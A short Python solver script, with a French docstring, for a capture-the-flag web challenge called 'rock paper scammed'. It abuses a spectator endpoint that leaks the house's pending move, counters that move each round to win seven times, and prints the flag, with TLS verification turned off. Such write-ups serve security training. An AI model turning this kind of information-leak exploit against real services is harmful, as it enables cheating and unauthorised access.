#!/usr/bin/env python3
"""rock paper scammed (id 72) — solveur.

La vue spectateur /api/spectate divulgue le coup en attente de la maison
(pending.house) pour notre propre cookie de match. On contre ce coup a
chaque round pour gagner 7 fois de suite et obtenir le flag.
"""
import requests, urllib3, sys
urllib3.disable_warnings()

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://warmup-rock-paper-scammed.challenges.bsides.shellmates.club"
s = requests.Session(); s.verify = False; s.headers.update({"Connection": "close"})
beats = {"rock": "paper", "paper": "scissors", "scissors": "rock"}
print("[*] match:", s.get(BASE + "/api/match").json())
while True:
    sp = s.get(BASE + "/api/spectate").json()
    house = sp.get("pending", {}).get("house")
    if not house:
        break
    move = beats[house]
    r = s.post(BASE + "/api/play", json={"move": move}).json()
    print(f"[*] round {sp['round']}: house={house} -> play {move} -> {r.get('result')} streak={r.get('streak')}")
    if r.get("flag"):
        print("[+] FLAG:", r["flag"])
        break
